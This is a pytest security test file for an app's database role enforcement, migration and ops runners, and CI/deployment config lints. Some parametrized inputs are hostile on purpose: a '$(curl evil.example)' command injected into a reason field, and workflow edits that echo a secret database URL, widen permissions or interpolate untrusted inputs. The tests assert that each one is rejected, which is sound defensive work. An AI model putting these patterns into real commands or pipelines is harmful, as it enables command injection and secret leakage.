"""Stage 1.0b security tests: runtime role enforcement, privileged runners, workflow
and blueprint lints. Runs only against throwaway databases (names contain "test")."""
import base64
import hashlib
import hmac
import importlib.util
import shutil
from pathlib import Path

import pytest
from sqlalchemy import create_engine, text
from sqlalchemy.engine import make_url
from sqlalchemy.pool import NullPool

import migrate_runner as mr
import ops_runner as opr
from core.db_role_check import UnsafeDatabaseRole, enforce_restricted_role, role_problems
from tests.support import database as testdb

REPO = Path(__file__).resolve().parents[2]
RENDER_SIM = "apex_render_default_sim"   # emulates Render's managed default user: CREATEROLE, not superuser
SIM_PASSWORD = "sim-password-for-throwaway-test-db-only"
LONG = "x" * 40


def _load(name):
    spec = importlib.util.spec_from_file_location(name, REPO / "scripts" / f"{name}.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def _url(base, user=None, password=None, database=None):
    u = make_url(base)
    if user:
        u = u.set(username=user, password=password)
    if database:
        u = u.set(database=database)
    return u.render_as_string(hide_password=False)


@pytest.fixture
def fresh_db(owner_engine):
    """Create (or recreate) a throwaway database; yields a factory(name, owner=None)."""
    admin = create_engine(testdb.owner_url(), poolclass=NullPool, isolation_level="AUTOCOMMIT")
    created = []

    def make(name, owner=None):
        assert "test" in name
        with admin.connect() as c:
            c.execute(text(f'DROP DATABASE IF EXISTS "{name}" WITH (FORCE)'))
            c.execute(text(f'CREATE DATABASE "{name}"' + (f' OWNER "{owner}"' if owner else "")))
        created.append(name)
        return _url(testdb.owner_url(), database=name)

    yield make
    with admin.connect() as c:
        for name in created:
            c.execute(text(f'DROP DATABASE IF EXISTS "{name}" WITH (FORCE)'))
    admin.dispose()


def _exec_admin(sql, **params):
    eng = create_engine(testdb.owner_url(), poolclass=NullPool, isolation_level="AUTOCOMMIT")
    try:
        with eng.connect() as c:
            return c.execute(text(sql), params).all() if sql.lstrip().upper().startswith("SELECT") else \
                c.execute(text(sql), params)
    finally:
        eng.dispose()


def _ensure_login_role(name, password, attrs="NOSUPERUSER NOCREATEDB NOCREATEROLE"):
    exists = _exec_admin("SELECT 1 FROM pg_roles WHERE rolname = :r", r=name)
    verb = "ALTER" if exists else "CREATE"
    _exec_admin(f"{verb} ROLE {name} WITH LOGIN {attrs} PASSWORD '{password}'")


def _ensure_render_sim():
    """On Render the default user creates the Phase 1 roles (via migration) and so
    holds ADMIN on them. Here they already exist cluster-wide (created by the test
    superuser), so grant the simulated default user the same ADMIN option."""
    _ensure_login_role(RENDER_SIM, SIM_PASSWORD, attrs="NOSUPERUSER CREATEDB CREATEROLE")
    _exec_admin(f"GRANT apex_app, apex_ops, apex_audit_reader TO {RENDER_SIM} "
                "WITH ADMIN TRUE, INHERIT FALSE, SET FALSE")


# =========================================================================== startup role check
def test_runtime_role_passes_startup_check():
    eng = create_engine(testdb.app_url(testdb.owner_url()), poolclass=NullPool)
    try:
        assert role_problems(eng) == []
        enforce_restricted_role(eng)
    finally:
        eng.dispose()


def test_owner_role_is_refused(owner_engine):
    problems = role_problems(owner_engine)
    assert any("rolsuper" in p for p in problems), problems
    with pytest.raises(UnsafeDatabaseRole):
        enforce_restricted_role(owner_engine)


@pytest.mark.parametrize("setup, expected", [
    ("GRANT CREATE ON SCHEMA public TO {r}", "can CREATE in schema public"),
    ("CREATE TABLE public.probe_owned (id int); ALTER TABLE public.probe_owned OWNER TO {r}", "owns relation"),
    ("GRANT apex_audit_reader TO {r}", "is a member of apex_audit_reader"),
])
def test_role_with_extra_privilege_is_refused(fresh_db, setup, expected):
    role = "apex_probe_role_test"
    _ensure_login_role(role, "probe-password-test-only")
    url = fresh_db("apex_rolecheck_test")
    eng = create_engine(url, poolclass=NullPool, isolation_level="AUTOCOMMIT")
    with eng.connect() as c:
        c.execute(text(f"GRANT USAGE ON SCHEMA public TO {role}"))
        for stmt in setup.format(r=role).split(";"):
            c.execute(text(stmt))
    eng.dispose()
    probe = create_engine(_url(url, role, "probe-password-test-only"), poolclass=NullPool)
    try:
        assert any(expected in p for p in role_problems(probe)), role_problems(probe)
    finally:
        probe.dispose()
        _exec_admin(f"REVOKE apex_audit_reader FROM {role}")


@pytest.mark.unit
def test_enforcement_requires_postgres():
    eng = create_engine("sqlite:///:memory:")
    assert role_problems(eng) and "requires PostgreSQL" in role_problems(eng)[0]


@pytest.mark.unit
@pytest.mark.parametrize("value", ["on", "true", "ENFORCE", ""])
def test_enforcement_setting_is_validated(value):
    from core.config import Settings

    with pytest.raises(ValueError):
        Settings(_env_file=None, DB_ROLE_ENFORCEMENT=value)


def test_api_startup_refuses_owner_connection(monkeypatch, owner_engine):
    from fastapi.testclient import TestClient

    import db.database
    from core.config import settings
    from main import app

    monkeypatch.setattr(settings, "DB_ROLE_ENFORCEMENT", "enforce")
    monkeypatch.setattr(db.database, "engine", owner_engine)
    with pytest.raises(UnsafeDatabaseRole):
        with TestClient(app):
            pass


def test_api_startup_accepts_runtime_role(monkeypatch):
    from fastapi.testclient import TestClient

    from core.config import settings
    from main import app

    monkeypatch.setattr(settings, "DB_ROLE_ENFORCEMENT", "enforce")
    with TestClient(app) as c:
        assert c.get("/api/v1/health/readiness").status_code == 200


# =========================================================================== migrate_runner
@pytest.mark.unit
def test_runner_rejects_unknown_or_missing_action(capsys):
    assert mr.main([], env={}) == 2
    assert mr.main(["drop-everything"], env={}) == 2
    assert mr.main(["upgrade", "extra"], env={}) == 2


@pytest.mark.unit
def test_runner_requires_postgres_migration_url():
    assert mr.main(["upgrade"], env={}) == 3
    assert mr.main(["upgrade"], env={"MIGRATION_DATABASE_URL": "sqlite:///x.db"}) == 3


@pytest.mark.unit
def test_runner_refuses_short_passwords_before_connecting(capsys):
    env = {"APEX_APP_PASSWORD": "short", "MIGRATION_DATABASE_URL": "postgresql://nobody@unreachable.invalid/x"}
    assert mr.main(["set-role-passwords"], env=env) == 3
    assert "shorter than" in capsys.readouterr().err
    assert mr.main(["set-role-passwords"], env={"MIGRATION_DATABASE_URL": "postgresql://h/x"}) == 3
    assert mr.main(["bootstrap-owner"], env={"APEX_OWNER_PASSWORD": "short",
                                             "MIGRATION_DATABASE_URL": "postgresql://h/x"}) == 3


@pytest.mark.unit
def test_scram_verifier_matches_postgres_format():
    pw, salt = "correct horse battery staple, long enough", b"0123456789abcdef"
    v = mr.scram_sha256_verifier(pw, salt=salt, iterations=4096)
    assert v.startswith("SCRAM-SHA-256$4096:" + base64.b64encode(salt).decode() + "$")
    assert pw not in v
    assert _scram_matches(v, pw) and not _scram_matches(v, pw + "!")


def _scram_matches(verifier, password):
    head, keys = verifier.split("$", 1)[1], verifier.split("$")[2]
    iterations, salt = head.split("$")[0].split(":")
    stored_key = keys.split(":")[0]
    salted = hashlib.pbkdf2_hmac("sha256", password.encode(), base64.b64decode(salt), int(iterations))
    client_key = hmac.new(salted, b"Client Key", hashlib.sha256).digest()
    return base64.b64encode(hashlib.sha256(client_key).digest()).decode() == stored_key


def test_runner_refuses_runtime_role(capsys):
    env = {"MIGRATION_DATABASE_URL": testdb.app_url(testdb.owner_url())}
    assert mr.main(["upgrade"], env=env) == 3
    assert "runtime role apex_app" in capsys.readouterr().err


def test_render_like_bootstrap_end_to_end(fresh_db, capsys):
    """Emulates the 1.0b cutover on a non-superuser CREATEROLE owner (Render's default
    user): migrate -> bootstrap-owner -> migrate as apex_owner -> set a runtime password."""
    _ensure_render_sim()
    db_url = fresh_db("apex_boot_test", owner=RENDER_SIM)
    _platform_enables_pgvector(db_url)
    sim_env = {"MIGRATION_DATABASE_URL": _url(db_url, RENDER_SIM, SIM_PASSWORD),
               "GITHUB_SHA": "abc123", "GITHUB_ACTOR": "operator-test", "GITHUB_RUN_ID": "42"}

    assert mr.main(["upgrade"], env=sim_env) == 0, capsys.readouterr().err

    owner_pw = "apex-owner-password-for-throwaway-test-only"
    assert mr.main(["bootstrap-owner"], env={**sim_env, "APEX_OWNER_PASSWORD": owner_pw}) == 0, \
        capsys.readouterr().err

    eng = create_engine(db_url, poolclass=NullPool)
    with eng.connect() as c:
        not_moved = c.execute(text(
            "SELECT c.relname FROM pg_class c JOIN pg_namespace n ON n.oid = c.relnamespace "
            "WHERE n.nspname IN ('public', 'ops') AND c.relkind IN ('r','S','v') "
            "AND pg_get_userbyid(c.relowner) <> 'apex_owner'")).scalars().all()
        funcs_not_moved = c.execute(text(
            "SELECT p.proname FROM pg_proc p JOIN pg_namespace n ON n.oid = p.pronamespace "
            "WHERE n.nspname IN ('public', 'ops') AND pg_get_userbyid(p.proowner) <> 'apex_owner' "
            "AND NOT EXISTS (SELECT 1 FROM pg_depend d WHERE d.objid = p.oid AND d.deptype = 'e')")).scalars().all()
        log = c.execute(text("SELECT action, status, git_sha, actor, run_id FROM ops.migration_log ORDER BY id")).all()
    eng.dispose()
    assert not_moved == [] and funcs_not_moved == []
    assert ("upgrade", "succeeded", "abc123", "operator-test", "42") in [tuple(r) for r in log]
    assert any(r[0] == "bootstrap-owner" and r[1] == "succeeded" for r in log)

    owner_env = {"MIGRATION_DATABASE_URL": _url(db_url, "apex_owner", owner_pw)}
    assert mr.main(["upgrade"], env=owner_env) == 0, capsys.readouterr().err
    assert mr.main(["verify"], env=owner_env) == 0
    assert "schema owner: yes" in capsys.readouterr().out

    reader_pw = "audit-reader-password-for-throwaway-test"
    assert mr.main(["set-role-passwords"], env={**sim_env, "APEX_AUDIT_READER_PASSWORD": reader_pw}) == 0
    out = capsys.readouterr()
    for secret in (reader_pw, owner_pw, SIM_PASSWORD):
        assert secret not in out.out + out.err
    stored = _exec_admin("SELECT rolpassword, rolcanlogin FROM pg_authid WHERE rolname = 'apex_audit_reader'")[0]
    assert stored[1] is True and _scram_matches(stored[0], reader_pw)


def _platform_enables_pgvector(db_url):
    """Managed platforms enable pgvector for the database (it is not a trusted
    extension, so the non-superuser owner cannot create it itself)."""
    eng = create_engine(db_url, poolclass=NullPool, isolation_level="AUTOCOMMIT")
    with eng.connect() as c:
        c.execute(text("CREATE EXTENSION IF NOT EXISTS vector"))
    eng.dispose()


def test_upgrade_without_pgvector_succeeds_and_retrieval_falls_back(fresh_db, capsys, monkeypatch):
    """Phase 3B: a platform that does not let the (non-superuser) migration role
    create pgvector must still migrate; vector scoring then uses exact real[] math."""
    from sqlalchemy.orm import Session

    from core.config import settings
    from docintel import retrieval

    _ensure_render_sim()
    db_url = fresh_db("apex_novector_test", owner=RENDER_SIM)
    env = {"MIGRATION_DATABASE_URL": _url(db_url, RENDER_SIM, SIM_PASSWORD)}
    assert mr.main(["upgrade"], env=env) == 0, capsys.readouterr().err
    eng = create_engine(db_url, poolclass=NullPool)
    try:
        with Session(eng) as s:
            assert s.execute(text("SELECT count(*) FROM pg_extension WHERE extname = 'vector'")).scalar() == 0
            assert s.execute(text("SELECT data_type FROM information_schema.columns "
                                  "WHERE table_name = 'doc_segments' AND column_name = 'embedding'")).scalar() == "ARRAY"
            assert retrieval.vector_backend(s) == "array"
            assert retrieval.search(s, workspace_id=1, decision_id=1, query="revenue", mode="semantic") == []
            monkeypatch.setattr(settings, "VECTOR_SEARCH", "pgvector")
            with pytest.raises(retrieval.VectorBackendUnavailable):
                retrieval.vector_backend(s)
    finally:
        eng.dispose()


def test_set_role_passwords_refuses_privileged_target(fresh_db, capsys):
    _ensure_render_sim()
    db_url = fresh_db("apex_boot_test", owner=RENDER_SIM)
    sim = _url(db_url, RENDER_SIM, SIM_PASSWORD)
    _exec_admin("ALTER ROLE apex_ops CREATEDB")
    try:
        assert mr.main(["set-role-passwords"], env={"MIGRATION_DATABASE_URL": sim, "APEX_OPS_PASSWORD": LONG}) == 3
        assert "privileged attributes" in capsys.readouterr().err
    finally:
        _exec_admin("ALTER ROLE apex_ops NOCREATEDB")


# =========================================================================== ops_runner
@pytest.mark.unit
@pytest.mark.parametrize("argv, env, code", [
    (["drop_table"], {"OPS_REASON": "a valid reason here"}, 2),
    ([], {"OPS_REASON": "a valid reason here"}, 2),
    (["whoami"], {"OPS_REASON": "short"}, 3),
    (["whoami"], {"OPS_REASON": "bad\nnewline reason text"}, 3),
    (["whoami"], {"OPS_REASON": "$(curl evil.example) injected"}, 3),
    (["whoami"], {"OPS_REASON": "a valid reason here"}, 3),  # no OPS_DATABASE_URL
])
def test_ops_runner_rejects_bad_invocations(argv, env, code):
    assert opr.main(argv, env=env) == code


def test_ops_runner_whoami_requires_apex_ops(capsys):
    env = {"OPS_REASON": "connectivity check for test", "OPS_DATABASE_URL": testdb.app_url(testdb.owner_url())}
    assert opr.main(["whoami"], env=env) == 3
    assert "expected apex_ops" in capsys.readouterr().err


# =========================================================================== isolation from the API
@pytest.mark.unit
def test_runners_are_not_reachable_from_the_api():
    ddl = _load("check_runtime_ddl")
    modules = ddl.runtime_modules(REPO)
    assert "migrate_runner" not in modules and "ops_runner" not in modules
    assert "core.db_role_check" in modules or "main" in modules


# =========================================================================== workflow lint
@pytest.mark.unit
def test_repository_workflows_pass_privileged_lint():
    assert _load("check_db_workflows").check(REPO / ".github" / "workflows") == []


def _mutated(tmp_path, name, old, new):
    d = tmp_path / "wf"
    shutil.copytree(REPO / ".github" / "workflows", d)
    p = d / name
    src = p.read_text()
    assert old in src, old
    p.write_text(src.replace(old, new, 1))
    return d


@pytest.mark.unit
@pytest.mark.parametrize("name, old, new, rule", [
    ("db-migrate.yml", "  workflow_dispatch:", "  push:\n  workflow_dispatch:", "P1"),
    ("db-migrate.yml", "permissions: {}", "permissions: write-all", "P2"),
    ("db-migrate.yml", "      actions: read", "      actions: write", "P2"),
    ("db-migrate.yml", " && github.ref == 'refs/heads/main'", "", "P3"),
    ("db-ops.yml", "vars.APEX_DB_WORKFLOWS_ENABLED == 'true' && ", "", "P3"),
    ("db-migrate.yml", "runs-on: [self-hosted, apex-db-private]", "runs-on: ubuntu-latest", "P4"),
    ("db-migrate.yml", "environment: ${{ inputs.environment }}-migrate", "environment: staging", "P5"),
    ("db-ops.yml", "options: [staging]", "options: [staging, production]", "P5"),
    ("db-migrate.yml", "@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2", "@v4", "P6"),
    ("db-migrate.yml", 'run: python -m migrate_runner "$RUNNER_ACTION"',
     "run: python -m migrate_runner ${{ inputs.action }}", "P7"),
    ("db-ops.yml", 'run: python -m ops_runner "$OPS_COMMAND"',
     'run: echo "${{ inputs.reason }}"', "P7"),
    ("db-migrate.yml", "        type: choice\n        options: [verify",
     "        type: string\n        options: [verify", "P8"),
    ("db-migrate.yml", "          persist-credentials: false", "          persist-credentials: true", "P9"),
    ("db-migrate.yml", "    timeout-minutes: 30", "    timeout-minutes: 30\n    continue-on-error: true", "P9"),
    ("ci.yml", "  pull_request:", "  pull_request_target:", "W1"),
    ("ci.yml", "        run: python scripts/check_production_boundaries.py",
     "        run: echo ${{ secrets.MIGRATION_DATABASE_URL }}", "W2"),
])
def test_workflow_lint_rejects_unsafe_changes(tmp_path, name, old, new, rule):
    problems = _load("check_db_workflows").check(_mutated(tmp_path, name, old, new))
    assert any(f" {rule}" in p or f"{rule} " in p for p in problems), problems


@pytest.mark.unit
def test_workflow_lint_requires_both_privileged_workflows(tmp_path):
    d = tmp_path / "wf"
    shutil.copytree(REPO / ".github" / "workflows", d)
    (d / "db-ops.yml").unlink()
    assert any("db-ops.yml: expected" in p for p in _load("check_db_workflows").check(d))


# =========================================================================== render blueprint lint
@pytest.mark.unit
def test_blueprints_pass_their_modes():
    lint = _load("check_render_config")
    assert lint.check(REPO / "render.yaml", "current") == []
    assert lint.check(REPO / "deploy" / "render.cutover.yaml", "target") == []
    # The free database plan is a cutover blocker (D1/D2), reported in cutover-ready mode.
    assert lint.check(REPO / "deploy" / "render.cutover.yaml", "cutover-ready") == ["R8: apex-postgres"]
    # The current blueprint is not cutover-safe.
    assert set(lint.check(REPO / "render.yaml", "target")) == {
        "R1: apex-backend", "R3: apex-backend", "R5: apex-backend", "R6: apex-backend", "R7: apex-backend"}


@pytest.mark.unit
@pytest.mark.parametrize("old, new, rule", [
    ("        sync: false\n      # Refuse", "        fromDatabase:\n          name: apex-postgres\n"
     "          property: connectionString\n      # Refuse", "R1"),
    ("startCommand: uvicorn main:app", "startCommand: alembic upgrade head && uvicorn main:app", "R3"),
    ("startCommand: uvicorn main:app", "startCommand: python -m migrate_runner upgrade && uvicorn main:app", "R3"),
    ("startCommand: python -m agent_runtime.worker",
     "startCommand: alembic upgrade head && python -m agent_runtime.worker", "R3"),
    ("    startCommand: python -m agent_runtime.worker\n    autoDeploy: false",
     "    startCommand: python -m agent_runtime.worker\n    autoDeploy: true", "R5"),
    ("    autoDeploy: false", "    autoDeploy: true", "R5"),
    ("        value: enforce", "        value: \"off\"", "R6"),
    ("      - key: NODE_VERSION", "      - key: DATABASE_URL\n        sync: false\n      - key: NODE_VERSION", "R2"),
    ("      - key: NODE_VERSION", "      - key: MIGRATION_DATABASE_URL\n        sync: false\n"
     "      - key: NODE_VERSION", "R4"),
    ("      - key: APP_ENV", "      - key: RENDER_API_KEY\n        sync: false\n      - key: APP_ENV", "R4"),
])
def test_render_lint_rejects_unsafe_target(tmp_path, old, new, rule):
    src = (REPO / "deploy" / "render.cutover.yaml").read_text()
    assert old in src, old
    p = tmp_path / "render.yaml"
    p.write_text(src.replace(old, new, 1))
    assert any(x.startswith(rule) for x in _load("check_render_config").check(p, "target"))


@pytest.mark.unit
def test_render_lint_current_mode_rejects_new_violations(tmp_path):
    src = (REPO / "render.yaml").read_text()
    p = tmp_path / "render.yaml"
    p.write_text(src.replace("      - key: NODE_VERSION",
                             "      - key: OPS_DATABASE_URL\n        sync: false\n      - key: NODE_VERSION", 1))
    assert _load("check_render_config").check(p, "current") == ["R2: apex-frontend", "R4: apex-frontend"]
